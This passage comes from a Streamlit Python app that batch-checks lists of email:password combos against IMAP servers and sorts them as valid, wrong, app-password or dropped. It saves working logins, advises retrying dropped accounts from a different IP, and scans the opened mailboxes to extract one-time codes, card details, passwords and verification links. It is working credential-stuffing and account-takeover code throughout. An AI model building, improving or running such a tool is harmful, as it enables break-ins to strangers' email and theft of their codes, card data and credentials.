                "Email:Password": f"{email_val}:{pass_val}",
                "Under-The-Hood Background Trace": full_trace
            })
          except Exception as row_ex:
            # v13.40: one unexpected row error used to abort the whole batch.
            failed_count += 1
            batch_logs.append(f"⚠️ [{datetime.now().strftime('%H:%M:%S')}] [FAILED] {line} — row error: {row_ex}")
            table_rows.append({
                "Time": datetime.now().strftime("%H:%M:%S"),
                "Status": "FAILED",
                "Email:Password": line,
                "Under-The-Hood Background Trace": f"Row-level exception: {row_ex}"
            })

        progress_bar.empty()
        status_display.empty()

        end_run_time = datetime.now()
        duration_delta = end_run_time - start_run_time
        dur_str = str(duration_delta).split(".")[0]
        if len(dur_str) == 5:
            dur_str = f"0:{dur_str}"

        st.session_state.batch_run_meta = {
            "started": start_time_str,
            "ended": end_run_time.strftime("%Y-%m-%d %H:%M:%S"),
            "duration": dur_str
        }

        st.session_state.batch_stats = {
            "valid": valid_count,
            "wrong": wrong_count,
            "appass": appass_count,
            "login_dropped": login_drop_count,          # v13.39
            "failed": failed_count
        }
        st.session_state.batch_results_table = table_rows
        st.session_state.batch_validation_logs = batch_logs

        if valid_count > 0:
            # v13.37: MERGE (deduped by email) instead of blind prepend, so the
            # engine's overwrite and this page's write can no longer fight.
            merge_into_clean_valid(new_valid_entries[1:])

        save_session_cache()
        flash(f"Batch validation complete. Valid: {valid_count}, Wrong: {wrong_count}, AppPass: {appass_count}, Dropped: {login_drop_count}, Failed: {failed_count}")
        st.rerun()
# @@END 032 SIDEBAR_BATCH


# @@BLOCK 033 STREAM_TABS deps=032
# Live Execution Stream & Analytics Dashboard
st.markdown("---")
tab_stream, tab_analytics = st.tabs(["⚡ Live Execution Stream", "📊 Live Report Log & Analytics"])

with tab_stream:
    _batch_logs = st.session_state.get("batch_validation_logs") or []
    if _batch_logs:
        # v13.86: the whole run was dumped into one st.code. A 500-row import
        # rendered 500 lines on every rerun; the tail is what anyone reads.
        _LOG_CAP = 300
        if len(_batch_logs) > _LOG_CAP:
            st.caption(f"Showing the last {_LOG_CAP} of {len(_batch_logs)} log line(s).")
            _batch_logs = _batch_logs[-_LOG_CAP:]
        st.code("\n".join(_batch_logs), language="text")
    else:
        st.caption("No batch validation execution logs recorded yet. Run a batch validation from the sidebar.")

with tab_analytics:
    meta = st.session_state.get("batch_run_meta")
    if meta:
        st.success(f"🎉 Check Complete! Started: {meta['started']} | Ended: {meta['ended']} | Duration: {meta['duration']}")

    stats = st.session_state.batch_stats
    # v13.40: five metrics side by side are ~70px each on a phone.
    a_row1 = st.columns(3)
    a_row2 = st.columns(2)
    with a_row1[0]:
        st.metric("✅ Valid", stats.get("valid", 0))
    with a_row1[1]:
        st.metric("❌ Wrong", stats.get("wrong", 0))
    with a_row1[2]:
        st.metric("🔑 AppPass", stats.get("appass", 0))
    with a_row2[0]:
        st.metric("🚪 Dropped", stats.get("login_dropped", 0))
    with a_row2[1]:
        st.metric("⚠️ Failed", stats.get("failed", 0))

    if stats.get("login_dropped"):
        st.warning(
            f"🚪 **{stats['login_dropped']} account(s) hit a LOGIN DROP** — the server answered, "
            f"accepted the LOGIN command and then closed the socket (* BYE). Those passwords are "
            f"still UNTESTED. Retry them from a different IP, or with an app password, before "
            f"discarding them."
        )

    st.markdown("#### Detailed Execution Log Table")
    if st.session_state.batch_results_table:
        st.dataframe(
            st.session_state.batch_results_table,
            column_order=("Time", "Status", "Email:Password", "Under-The-Hood Background Trace"),
            width="stretch",
            hide_index=True
        )
        # v13.40: results were session-only with no export.
        _csv = io.StringIO()
        _w = csv.DictWriter(_csv, fieldnames=["Time", "Status", "Email:Password", "Under-The-Hood Background Trace"])
        _w.writeheader()
        _w.writerows(st.session_state.batch_results_table)
        st.download_button(
            "⬇️ Download This Run (CSV)",
            data=_csv.getvalue(),
            file_name=f"batch_run_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",
            mime="text/csv",
            width="stretch",
            key="dl_batch_csv",
        )
    else:
        st.caption("No table results available yet.")
# @@END 033 STREAM_TABS


# @@BLOCK 034 SIDEBAR_OVERRIDES_LOGIN deps=033
st.sidebar.markdown("---")

st.sidebar.text_input("Email override", key="custom_email")
st.sidebar.text_input("Password override", type="password", key="custom_pass")
st.sidebar.text_input("IMAP host override", key="custom_host")

if st.sidebar.button("🔑 Login & Save Account", type="primary", width="stretch"):
    c_email = st.session_state.custom_email.strip()
    c_pass = st.session_state.custom_pass.strip()
    c_override = st.session_state.custom_host.strip()
    if not c_email or not c_pass:
        st.sidebar.error("Please enter both Email and Password override.")
    else:
        hosts = candidate_hosts(c_email, override_host=c_override)
        success, connected_host, discovered_folders = False, "", ["INBOX"]
        last_err = ""
        test_mail = None

        with st.spinner("Connecting, authenticating & discovering folders..."):
            for host in hosts:
                try:
                    test_mail = open_mail(c_email, c_pass, host)
                    discovered_folders = list_folders(test_mail, email_addr=c_email, host_val=host)
                    connected_host = host
                    success = True
                    break
                except MsVerdict as mv:                    # v13.37: stop hopping
                    last_err = f"{host}: {mv.detail} [{mv.verdict}]"
                    if test_mail:
                        try:
                            test_mail.logout()
                        except Exception:
                            pass
                    break
                except Exception as ex:
                    last_err = f"{host}: {ex}"
                    if test_mail:
                        try:
                            test_mail.logout()
                        except Exception:
                            pass

        if success:
            combo = f"{c_email}:{c_pass}"
            _combo_key = f"{combo}@{connected_host}:{st.session_state.app_config.get('imap_port', 993)}"

            if st.session_state.active_mail and st.session_state.get("connected_account_combo") != _combo_key:
                try:
                    st.session_state.active_mail.logout()
                except Exception:
                    pass

            st.session_state.active_mail = test_mail
            st.session_state.connected_account_combo = _combo_key

            found_timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            new_entry_line = f"{combo} | Found: {found_timestamp}\n"

            # v13.40: every login prepended another copy of the same account.
            _keep = []
            if os.path.exists(MANUAL_VALID_FILE):
                with open(MANUAL_VALID_FILE, "r", encoding="utf-8", errors="ignore") as f:
                    for _ln in f:
                        _raw = _ln.strip()
                        if not _raw or _raw.startswith("#"):
                            continue
                        _c = _combo_of(_raw)
                        if _c.lower() == combo.lower():
                            continue
                        _keep.append(_ln if _ln.endswith("\n") else _ln + "\n")

            # v13.86: plain open(...,"w") truncated the list if the write died
            # halfway. Unique temp + replace, as everywhere else.
            _mtmp = _tmp_path(MANUAL_VALID_FILE)
            try:
                with open(_mtmp, "w", encoding="utf-8") as f:
                    f.write(new_entry_line)
                    f.writelines(_keep)
                os.replace(_mtmp, MANUAL_VALID_FILE)
            finally:
                if os.path.exists(_mtmp):
                    try:
                        os.remove(_mtmp)
                    except Exception:
                        pass

            save_last_account(combo)
            st.session_state.forced_account = combo
            st.session_state.mb_host = connected_host
            st.session_state.mb_folders = discovered_folders
            # The selectbox with key "selected_account" was already created in
            # block 029 this run, so writing that key here is too late.  Queue
            # it instead and let block 029 consume it BEFORE the widget exists.
            st.session_state["_pending_selected_account"] = combo
            save_session_cache()
            flash(f"Connected: {connected_host} ({len(discovered_folders)} folders)")
            st.rerun()
        else:
            st.sidebar.error(f"❌ Login failed: {last_err}")
# @@END 034 SIDEBAR_OVERRIDES_LOGIN


# @@BLOCK 035 REFRESH_AND_PORTAL deps=034
active_email, active_password = "", ""
if actual_pick != "none" and ":" in actual_pick:
    active_email, active_password = actual_pick.split(":", 1)

# The loaded rows belong to ONE mailbox. IMAP uids are per-mailbox, so the
# moment the account dropdown moves, every uid in current_messages,
# otp_messages and search_messages points at whatever happens to sit at that
# number in the NEW mailbox. mailview's full_raw() dials with the current
# account, so a >256 KB row or any row carrying cid: would fetch a stranger's
# message (or nothing) and render it under the old subject.
#
# _stream_account is deliberately NOT in the _UI_TEXT whitelist: a restored
# session comes back with rows AND with no marker, so the marker is simply
# re-set and the restored rows are kept. Only a real move clears.
_prev_account = st.session_state.get("_stream_account")
if active_email and _prev_account != active_email:
    _had_rows = bool(st.session_state.get("current_messages")
                     or st.session_state.get("otp_messages")
                     or st.session_state.get("search_messages"))
    st.session_state["_stream_account"] = active_email
    if _prev_account:
        for _bucket in ("current_messages", "otp_messages", "search_messages"):
            st.session_state[_bucket] = []
        st.session_state["search_match_ids"] = []
        st.session_state["total_matched_count"] = 0
        st.session_state["search_total_matched_count"] = 0
        st.session_state["otp_total_matched_count"] = 0
        st.session_state["current_page"] = 1
        st.session_state["search_current_page"] = 1
        st.session_state["otp_current_page"] = 1
        st.session_state["bot_current_page"] = 1
        st.session_state["stream_page_rows"] = 0
        st.session_state["search_page_rows"] = 0
        st.session_state["otp_page_rows"] = 0
        save_session_cache()
        if _had_rows:
            st.info(f"Account changed - cleared the rows loaded from {_prev_account}. "
                    "Press Connect & Discover Folders, then load again.")

# v13.40: 'override' was assigned and never used; show the effective host instead.
if active_email:
    st.caption(f"Effective host: `{resolve_active_host(active_email) or '(none)'}` · port {st.session_state.app_config.get('imap_port', 993)}")

if st.sidebar.button("🔄 Refresh Inbox", type="secondary", width="stretch"):
    if active_email and active_password:
        host = resolve_active_host(active_email)
        try:
            refresh_page_size = _ui_int(st.session_state.get("page_size_sel"), 5, 200, 15)
            refresh_sort_order = st.session_state.get("sort_order_sel")
            if refresh_sort_order not in ("Newest First", "Oldest First"):
                refresh_sort_order = "Newest First"
            with st.spinner("Refreshing Inbox..."):
                mail_obj = get_active_mail(active_email, active_password, host)
                st.session_state.current_messages = fetch_messages_paginated(
                    mail_obj, active_email, active_password, host, ["INBOX"], mode="FOLDER_ONLY",
                    page_size=refresh_page_size, page_number=1,
                    sort_order=refresh_sort_order, log_target="DEBUG"
                )
                st.session_state.current_page = 1
                save_session_cache()
                flash("Inbox refreshed successfully.")
                st.rerun()
        except MsVerdict as mv:                            # v13.37
            st.sidebar.error(f"{mv.verdict}: {mv.detail}")
        except Exception as e:
            st.sidebar.error(f"Refresh failed: {e}")

st.sidebar.button(
    "↩ Restore Mailbox Reader Settings to Defaults",
    type="secondary",
    width="stretch",
    on_click=_reader_ui_reset_settings,
    help="Reset mailbox display, filtering, and page-size preferences. Your account and loaded messages are kept.",
)
if st.session_state.pop("_reader_settings_reset_notice", False):
    st.sidebar.success("Mailbox Reader settings restored to defaults.")

if active_email and active_password:
    st.sidebar.markdown("---")
    st.sidebar.subheader("🌐 Webmail Portal & Credentials")
    portal_url = get_webmail_portal(active_email)
    st.sidebar.markdown(f"[Open Webmail Portal]({portal_url})", unsafe_allow_html=True)
    st.sidebar.text_input("Copy Credentials", value=f"{active_email}:{active_password}", key="copy_creds_box")
# @@END 035 REFRESH_AND_PORTAL


# @@BLOCK 036 CONNECT_DISCOVER deps=035
if st.button("Connect & Discover Folders", type="primary", width="stretch"):
    if actual_pick == "none" or not actual_pick or ":" not in actual_pick:
        st.error("Please select a valid account from the dropdown list first.")
    else:
        acc_email, acc_pass = actual_pick.split(":", 1)
        _all_hosts = candidate_hosts(acc_email)
        # v13.86: the whole ladder was walked at connection_timeout, so a dead
        # domain was ~20 hosts x 15 s of dead air with no output at all. Six is
        # the cap the batch path already uses, and the leftover count is reported
        # rather than swallowed.
        _MAX_HOSTS = 6
        hosts = _all_hosts[:_MAX_HOSTS]
        _untried = max(0, len(_all_hosts) - _MAX_HOSTS)
        last, connected_host, folders, success = "no host", "", ["INBOX"], False
        test_mail = None

        connect_started = time.perf_counter()
        login_elapsed = 0.0
        folder_list_elapsed = 0.0
        with st.status(f"Connecting to {acc_email} and discovering folders...",
                       expanded=True) as connect_status:
            for host in hosts:
                try:
                    connect_status.update(label=f"Connecting to {host}...")
                    login_started = time.perf_counter()
                    test_mail = open_mail(acc_email, acc_pass, host)
                    login_elapsed = time.perf_counter() - login_started
                    connect_status.update(
                        label=f"Connected to {host} in {login_elapsed:.1f}s; listing folders..."
                    )
                    folder_list_started = time.perf_counter()
                    folders = list_folders(test_mail, email_addr=acc_email, host_val=host)
                    folder_list_elapsed = time.perf_counter() - folder_list_started
                    connected_host = host
                    success = True
                    break
                except MsVerdict as mv:                    # v13.37
                    last = f"{host}: {mv.detail} [{mv.verdict}]"
                    if test_mail:
                        try:
                            test_mail.logout()
                        except Exception:
                            pass
                    break
                except Exception as e:
                    last = f"{host}: {e}"
                    if test_mail:
                        try:
                            test_mail.logout()
                        except Exception:
                            pass

        if success:
            connect_status.update(
                label=(f"Connected to {connected_host}: login {login_elapsed:.1f}s, "
                       f"folder discovery {folder_list_elapsed:.1f}s, "
                       f"total {time.perf_counter() - connect_started:.1f}s"),
                state="complete",
                expanded=False,
            )
            combo = f"{acc_email}:{acc_pass}"
            _combo_key = f"{combo}@{connected_host}:{st.session_state.app_config.get('imap_port', 993)}"
            if st.session_state.active_mail and st.session_state.get("connected_account_combo") != _combo_key:
                try:
                    st.session_state.active_mail.logout()
                except Exception:
                    pass

            st.session_state.active_mail = test_mail
            st.session_state.connected_account_combo = _combo_key
            st.session_state.mb_host = connected_host
            st.session_state.mb_folders = folders
            save_session_cache()
            log(f"Discovered {len(folders)} folders via {connected_host}")
            flash(f"Connected: {connected_host} ({len(folders)} folders) — path: {_conn_path()}; "
                  f"login {login_elapsed:.1f}s, folder discovery {folder_list_elapsed:.1f}s")
            st.rerun()
        else:
            connect_status.update(
                label=f"Connection failed after {time.perf_counter() - connect_started:.1f}s: {last}",
                state="error",
                expanded=True,
            )
            _tail = f" — {_untried} more host(s) untried" if _untried else ""
            if acc_email.split("@")[-1].lower() in ZERO_ACCESS_PROVIDERS:
                st.error(f"{last}{_tail} — this provider has no standard IMAP endpoint (needs an app password / bridge).")
            else:
                st.error(last + _tail)
# @@END 036 CONNECT_DISCOVER


# @@BLOCK 037 FOLDER_LOGS_AND_CONTROLS deps=036
if st.session_state.folder_debug_logs:
    with st.expander("🛠️ Folder Discovery Diagnostic Traces", expanded=False):
        st.code(diag_text("folder_debug_logs"), language="text")

# The folder selectbox and the page-size slider had NO key, so they reset to the
# first folder and 15 rows on every rerun - let alone a reload. Both are keyed,
# restored, and validated against the live folder list (a restored folder that is
# no longer listed would raise).
_folders_now = st.session_state.get("mb_folders") or ["INBOX"]
if st.session_state.get("folder_sel") not in _folders_now:
    st.session_state["folder_sel"] = _folders_now[0]

if st.session_state.get("sort_order_sel") not in ("Newest First", "Oldest First"):
    st.session_state["sort_order_sel"] = "Newest First"
if not isinstance(st.session_state.get("page_size_sel"), int):
    st.session_state["page_size_sel"] = 15

col1, col2, col3 = st.columns([2, 1, 1])
with col1:
    folder = st.selectbox("Select Mail Folder", _folders_now, key="folder_sel")
with col2:
    page_size = st.slider("Page size", 5, 200, key="page_size_sel")
with col3:
    sort_order = st.selectbox("Sort Order", ["Newest First", "Oldest First"], key="sort_order_sel")

# The stream pager reads this; keep it in step with the slider.
st.session_state["stream_page_size"] = page_size

# Focus the mail scope (account | folder | mode | page). A change clears the
# previous mail's body edits and restores this one's.
_reader_scope_apply(f"{active_email}|{folder}|FOLDER|{st.session_state.get('current_page', 1)}")

if st.button("📂 Load Folder Messages", type="primary", width="stretch"):
    host = resolve_active_host(active_email)
    if not active_email or not active_password or not host:
        st.error("Please connect and load folders first.")
    else:
        try:
            load_started = time.perf_counter()
            with st.spinner(f"Loading folder '{folder}'..."):
                mail = get_active_mail(active_email, active_password, host)
                msgs = fetch_messages_paginated(
                    mail, active_email, active_password, host, [folder], mode="FOLDER_ONLY",
                    page_size=page_size, page_number=1, sort_order=sort_order, log_target="DEBUG"
                )
                st.session_state.current_messages = msgs
                st.session_state.current_page = 1
                save_session_cache()
                load_elapsed = time.perf_counter() - load_started
                log(f"Loaded {len(msgs)} messages from folder '{folder}' in {load_elapsed:.2f}s.")
                flash(f"Loaded {len(msgs)} messages from '{folder}' in {load_elapsed:.1f}s.")
                st.rerun()
        except Exception as e:
            st.error(str(e))

# Action confirmations belong beside the mailbox controls that produced them,
# not between the hero and the rest of the page.
render_flash()
# @@END 037 FOLDER_LOGS_AND_CONTROLS


# @@BLOCK 038 MAIN_STREAM deps=037
def _reader_reload_page(page_no, folders, mode, page_size, sort_order, log_target,
                        bucket, query="", field="TEXT", defer_search_bodies=False,
                        precomputed_matches=None, max_search_depth=None,
                        match_ids_out=None):
    """Re-fetch one page for a pager button."""
    host = resolve_active_host(active_email)
    if not active_email or not active_password or not host:
        st.error("Reconnect first - this session lost its mailbox (restored tab, "
                 "dropped socket or redeploy). Use Connect & Discover Folders.")
        return
    try:
        mail = get_active_mail(active_email, active_password, host)
        msgs = fetch_messages_paginated(
            mail, active_email, active_password, host, folders, query, field,
            mode=mode, page_size=page_size, page_number=page_no,
            sort_order=sort_order, log_target=log_target,
            defer_search_bodies=defer_search_bodies,
            precomputed_matches=precomputed_matches,
            max_search_depth=max_search_depth,
            match_ids_out=match_ids_out)
    except Exception as exc:
        st.error(str(exc))
        return
    st.session_state[bucket] = msgs
    save_session_cache()
    st.rerun()


def _reader_load_search_message_body(message, host):
    mail = get_active_mail(active_email, active_password, host)
    real_folder = encode_imap_utf7(get_imap_path(message["folder"]))
    sel_typ, sel_data = mail.select(f'"{real_folder}"', readonly=True)
    if sel_typ != "OK":
        raise RuntimeError(f"Could not select '{message['folder']}': {sel_data}")
    typ, data = mail.fetch(message["id"], "(FLAGS BODY.PEEK[])")
    if typ != "OK" or not data or not isinstance(data[0], tuple):
        raise RuntimeError(f"Could not load message {message['id']}: {typ} {data}")
    parsed = _parse_imap_message(
        data[0][1], message["id"], message["folder"], str(data[0][0]),
        load_body=True,
    )
    message.update(parsed)
    save_session_cache()


# One switch for the whole page. Off = no pixel ever calls home.
if "mv_remote" not in st.session_state:
    st.session_state["mv_remote"] = False
_mv_remote = st.checkbox(
    "Load remote images in HTML view (tracking pixels fire)", key="mv_remote",
    help="Inline cid: images are always shown - they are embedded in the message "
         "itself. This switch is only about images hosted on the sender's server. "
         "While this is ON every message renders as HTML, not text.")

# The global view mode. It was a per-message radio defaulting to Text, so "load
# remote images" changed nothing on screen and every row needed its own click.
# Persisted, and forced to HTML while the remote switch is on.
if st.session_state.get("mv_view") not in ("Text", "HTML"):
    st.session_state["mv_view"] = "HTML" if _mv_remote else "Text"
# the switch forces HTML, so the radio must SAY HTML. Writing the key before the
# widget is created is legal; without it the control read "Text" while every row
# rendered markup.
if _mv_remote:
    st.session_state["mv_view"] = "HTML"
_mv_view = st.radio("Message view", ["Text", "HTML"], horizontal=True, key="mv_view")
if _mv_view == "HTML":
    with st.expander("🎨 HTML display settings", expanded=False):
        if st.session_state.get("mv_html_contrast") not in ("Balanced", "Maximum", "Original"):
            st.session_state["mv_html_contrast"] = "Balanced"
        _mv_html_contrast = st.selectbox(
            "HTML text contrast",
            ["Balanced", "Maximum", "Original"],
            key="mv_html_contrast",
            help="Balanced improves readability; Maximum forces black text and blue links; Original preserves sender styling.",
        )
        _mv_html_brightness = st.slider(
            "HTML email brightness",
            min_value=50,
            max_value=100,
            step=5,
            key="mv_html_brightness",
            help="Adjusts the brightness of the full rendered email in every contrast mode.",
        )
        _mv_html_weight = st.slider(
            "HTML text boldness",
            min_value=300,
            max_value=700,
            step=50,
            key="mv_html_weight",
            help="Adjusts ordinary HTML text in Balanced and Maximum modes; Original preserves the email's styling.",
        )
        _mv_html_sharpness = st.slider(
            "HTML text sharpness",
            min_value=0,
            max_value=50,
            step=5,
            key="mv_html_sharpness",
            help="Adds a subtle text edge in Balanced and Maximum modes; Original preserves the email's styling.",
        )
else:
    _mv_html_contrast = "Original"
    _mv_html_brightness = 100
    _mv_html_weight = 400
    _mv_html_sharpness = 0


def _mv_mail():
    """Open mailbox for mailview's on-demand full fetch."""
    return get_active_mail(active_email, active_password,
                           resolve_active_host(active_email))


def _render_body(key: str, msg: dict) -> None:
    """The one body-render path for the stream, the OTP scanner and deep search.

    A stale renderer raises TypeError on view=/ns=; anything else can raise too.
    Either way the row must still show its body, so every failure degrades to the
    plain text_area instead of taking the page down. The second try covers the
    case where the renderer already drew the box before it failed.
    """
    if mailview is not None and hasattr(mailview, "render_auto"):
        try:
            mailview.render_auto(st, msg, key, _mv_mail, allow_remote=_mv_remote,
                                 view=_mv_view, ns=active_email,
                                 contrast=_mv_html_contrast,
                                 brightness=_mv_html_brightness,
                                 text_weight=_mv_html_weight,
                                 text_sharpness=_mv_html_sharpness / 100.0)
            return
        except TypeError as ex:
            st.caption(f"body renderer mismatch ({ex}) - plain text shown")
        except Exception as ex:
            st.caption(f"body render failed ({ex}) - plain text shown")
    try:
        st.text_area("Cleaned Message Body", height=150, key=key)
    except Exception:
        st.caption("(body shown above)")


def _move_sel(key: str) -> str:
    """A per-message Move-to selectbox whose stored value is always legal.

    v13.86: the key was unique per message but never validated, so a folder list
    that shrank (a deleted folder, or a different account's folders) left a key
    pointing at an option st.selectbox no longer offers and the widget raised.
    Seeding before the widget exists this run is legal.
    """
    _opts = st.session_state.get("mb_folders") or ["INBOX"]
    if st.session_state.get(key) not in _opts:
        st.session_state[key] = _opts[0]
    return st.selectbox("Move to", _opts, key=key)


# Main Message Stream
# THE STREAM DOES NOT FILTER. It is the main stream - everything loaded is shown
# unless the filter below says otherwise. Three states, not two: a bare "only
# bots" checkbox could not express "show me real mail and hide the noise", which
# is the common case once a scan has loaded a mailbox full of OTP rows.
# bot_filter_mode is kept as a derived boolean for anything still reading it, and
# a stored True from before this change migrates to "Only bots".
_BOT_FILTER_VIEWS = ["All", "Only bots", "Hide bots"]
if st.session_state.get("bot_filter_view") not in _BOT_FILTER_VIEWS:
    st.session_state["bot_filter_view"] = "Only bots" if st.session_state.get("bot_filter_mode") else "All"
_bot_view = st.radio(
    "Stream filter", _BOT_FILTER_VIEWS, horizontal=True, key="bot_filter_view",
    help="All = every loaded row. Only bots = just the rows already classified as "
         "bot / OTP / Telegram. Hide bots lets you choose which detected categories "
         "to remove. Nothing is deleted from the mailbox in any mode.")
st.session_state["bot_filter_mode"] = (_bot_view == "Only bots")

if _bot_view == "Only bots":
    active_msgs = [m for m in st.session_state.current_messages if m.get("is_bot")]
    st.info("🤖 Stream filtered to detected bot / Telegram / blacklist rows. Set the filter to All for everything.")
elif _bot_view == "Hide bots":
    if "bot_hide_categories" not in st.session_state:
        st.session_state["bot_hide_categories"] = list(_BOT_HIDE_DEFAULTS)
    _hide_categories = st.multiselect(
        "Categories to hide",
        options=_BOT_HIDE_CATEGORIES,
        key="bot_hide_categories",
        help="Choose one or more detected classifications. Messages matching any selected category are hidden.",
    )
    _hide_category_set = set(_hide_categories)
    active_msgs = [
        m for m in st.session_state.current_messages
        if not (_hide_category_set.intersection(m.get("categories") or []))
    ]
    if _hide_categories:
        st.info(f"🧹 Hiding messages classified as: {', '.join(_hide_categories)}. Set the filter to All to bring them back.")
    else:
        st.info("🧹 No categories selected, so no messages are hidden.")
else:
    active_msgs = st.session_state.current_messages

page_size = max(5, min(200, int(st.session_state.get("stream_page_size") or page_size)))
total_msgs = st.session_state.total_matched_count or len(active_msgs)

if _bot_view != "All":
    _bots_loaded = sum(
        1 for m in st.session_state.current_messages
        if (_hide_category_set.intersection(m.get("categories") or []))
    ) if _bot_view == "Hide bots" else sum(
        1 for m in st.session_state.current_messages if m.get("is_bot")
    )
    st.caption(f"🤖 {_bots_loaded} row(s) match the active filter among {len(st.session_state.current_messages)} loaded. "
               "Filtering is per page, so a page can look short.")

if len(active_msgs) > 0 or total_msgs > 0:
    st.markdown("---")

    total_pages = max(1, math.ceil(total_msgs / max(1, page_size)))
    curr_p = max(1, min(int(st.session_state.current_page or 1), total_pages))
    st.session_state.current_page = curr_p

    with st.expander(f"✉️ Main Message Stream — Page {curr_p} of {total_pages} ({total_msgs} Total Matches)", expanded=False):
        st.markdown(f"**Showing Page {curr_p} of {total_pages} (Total Server Matches: {total_msgs})**")
        if not active_msgs:
            st.caption("This page is empty - it failed to fetch, or the stream filter removed every row. Use Next / Previous.")

        # truthy, not "is not None": stream_page_rows is 0 in a restored session
        # that never fetched, and 0 != total would caption a false shortfall.
        _rows = st.session_state.get("stream_page_rows")
        if _rows and _rows != total_msgs:
            st.caption(f"{_rows} of {total_msgs} server matches survived the fetch on this page.")

        for idx, msg in enumerate(active_msgs):
            with st.expander(
                msg_label(msg, idx),
                expanded=False,
                key=f"main_msg_{idx}_{msg.get('folder', '')}_{msg.get('id', '')}",
                on_change="rerun",
            ) as message_expander:
                if not message_expander.open:
                    continue
                st.write(f"**Folder:** {msg['folder']}")
                st.write(f"**From:** {msg['from']}")
                st.write(f"**To:** {msg['to']}")
                st.write(f"**Subject:** {msg['subject']}")
                st.write(f"**Date:** {msg['date']}")
                st.write(f"**IMAP Message ID:** {msg['id']} | **Size:** {msg['size_bytes']} bytes")

                if msg.get("categories"):
                    st.info(f"🏷️ **Detected Classifications:** {' | '.join(msg['categories'])}")
                if msg["pins"]:
                    st.success(f"🔑 **Extracted PINs / Verification Codes:** {', '.join(msg['pins'])}")
                if msg.get("cards"):
                    st.warning(f"💳 **Detected Debit / Credit Card / Transaction Details:** {', '.join(msg['cards'])}")
                if msg.get("creds"):
                    st.info(f"🔒 **Extracted Login/Credential Passwords:** {', '.join(msg['creds'])}")
                if msg["links"]:
                    st.markdown("🔗 **Actionable Verification Links:**")
                    for link in msg["links"]:
                        st.markdown(f"- [{link}]({link})", unsafe_allow_html=True)

                st.markdown("---")
                # v13.86: the key carried `idx`, the row's POSITION. Changing the
                # stream filter renumbers the page, so every body box got a new
                # key and the edit in it was silently replaced by the original
                # body. folder+id is stable for the life of the message.
                _body_key = f"body_{msg['folder']}_{msg['id']}"
                if _body_key not in st.session_state:
                    st.session_state[_body_key] = msg["body"]
                _render_body(_body_key, msg)

                op_col1, op_col2, op_col3, op_col4 = st.columns(4)
                host = resolve_active_host(active_email)
                real_imap_folder = get_imap_path(msg['folder'])
                real_imap_encoded = encode_imap_utf7(real_imap_folder)

                with op_col1:
                    if not msg["is_read"]:
                        if st.button("Mark as Read", key=f"read_{msg['folder']}_{msg['id']}_{idx}"):
                            try:
                                m_client = get_active_mail(active_email, active_password, host)
                                m_client.select(f'"{real_imap_encoded}"', readonly=False)
                                m_client.store(msg["id"], '+FLAGS', '\\Seen')
                                msg["is_read"] = True
                                save_session_cache()
                                flash("Marked as read.")
                                st.rerun()
                            except Exception as ex:
                                st.error(str(ex))

                with op_col2:
                    target_move = _move_sel(f"mv_sel_{msg['folder']}_{msg['id']}")
                    if st.button("Move Message", key=f"mv_btn_{msg['folder']}_{msg['id']}_{idx}"):
                        try:
                            m_client = get_active_mail(active_email, active_password, host)
                            move_message(m_client, msg["folder"], msg["id"], target_move)
                            drop_msg("current_messages", msg)
                            save_session_cache()
                            flash(f"Moved to {target_move}.")
                            st.rerun()
                        except Exception as ex:
                            st.error(str(ex))

                with op_col3:
                    del_label = "Delete Bot Msg" if msg["is_bot"] else "Delete Message"
                    if st.button(del_label, key=f"del_{msg['folder']}_{msg['id']}_{idx}", type="primary" if msg["is_bot"] else "secondary"):
                        try:
                            m_client = get_active_mail(active_email, active_password, host)
                            m_client.select(f'"{real_imap_encoded}"', readonly=False)
                            m_client.store(msg["id"], '+FLAGS', '\\Deleted')
                            m_client.expunge()
                            drop_msg("current_messages", msg)
                            save_session_cache()
                            flash("Message deleted.")
                            st.rerun()
                        except Exception as ex:
                            st.error(str(ex))

                with op_col4:
                    with st.popover("View Raw RFC822"):
                        st.code(msg.get("raw", b"").decode("utf-8", errors="ignore"))

        st.markdown("---")
        p_col1, p_col2, p_col3 = st.columns([1, 2, 1])

        with p_col1:
            if st.button("Previous Page", disabled=(curr_p <= 1), width="stretch", key="msg_stream_prev"):
                st.session_state.current_page = curr_p - 1
                _reader_reload_page(st.session_state.current_page, [folder], "FOLDER_ONLY",
                                    page_size, sort_order, "DEBUG", "current_messages")

        with p_col2:
            st.markdown(f"<h4 style='text-align: center; margin: 0;'>Page {curr_p} of {total_pages}</h4>", unsafe_allow_html=True)

        with p_col3:
            if st.button("Next Page", disabled=(curr_p >= total_pages), width="stretch", key="msg_stream_next"):
                st.session_state.current_page = curr_p + 1
                _reader_reload_page(st.session_state.current_page, [folder], "FOLDER_ONLY",
                                    page_size, sort_order, "DEBUG", "current_messages")
# @@END 038 MAIN_STREAM


# @@BLOCK 039 OTP_SCANNER deps=038
# Standalone OTP / Debit / Sensitive Data Scanner
st.markdown("---")
# A CHECKBOX, not an expander. An expander's open/closed state is widget state
# Streamlit throws away on every rerun, so the panel shut itself the moment you
# touched anything inside it. A checkbox persists (and is written to disk).
hub_otp_open = st.checkbox(
    "🔑 Standalone OTP, Debit/Credit Cards & Sensitive Data Scanner", key="hub_otp_open")
if hub_otp_open:
    st.markdown("#### Dynamic OTP, Password, Debit & Credit Cards, Gift Cards, Telegram & Credential Scanner Controls")

    # Every widget below is SEEDED and created key-only. A widget given BOTH a
    # default and a session_state value warns on every rerun after the first.
    if "otp_scan_scope" not in st.session_state:
        st.session_state["otp_scan_scope"] = ["INBOX"]
    if "otp_category_select" not in st.session_state:
        st.session_state["otp_category_select"] = ["All Security Categories"]
    if "otp_page_size_slider" not in st.session_state:
        st.session_state["otp_page_size_slider"] = 15
    if "otp_clean_toggle" not in st.session_state:
        st.session_state["otp_clean_toggle"] = True
    if "otp_regex_chk" not in st.session_state:
        st.session_state["otp_regex_chk"] = True
    if "otp_all_folders" not in st.session_state:
        st.session_state["otp_all_folders"] = False
    if "otp_custom_kw" not in st.session_state:
        st.session_state["otp_custom_kw"] = ""
    if "otp_blacklist_kw" not in st.session_state:
        st.session_state["otp_blacklist_kw"] = "Telegram, spam, scam, promo"
    if st.session_state.get("otp_search_field") not in ("TEXT", "SUBJECT", "BODY", "FROM"):
        st.session_state["otp_search_field"] = "TEXT"
    if not isinstance(st.session_state.get("otp_page_size_slider"), int):
        st.session_state["otp_page_size_slider"] = 15

    otp_folder_options = _ui_folder_options()
    # a restored scope can name a folder this account does not have
    _otp_scope_keep = [f for f in (st.session_state.get("otp_scan_scope") or []) if f in otp_folder_options]
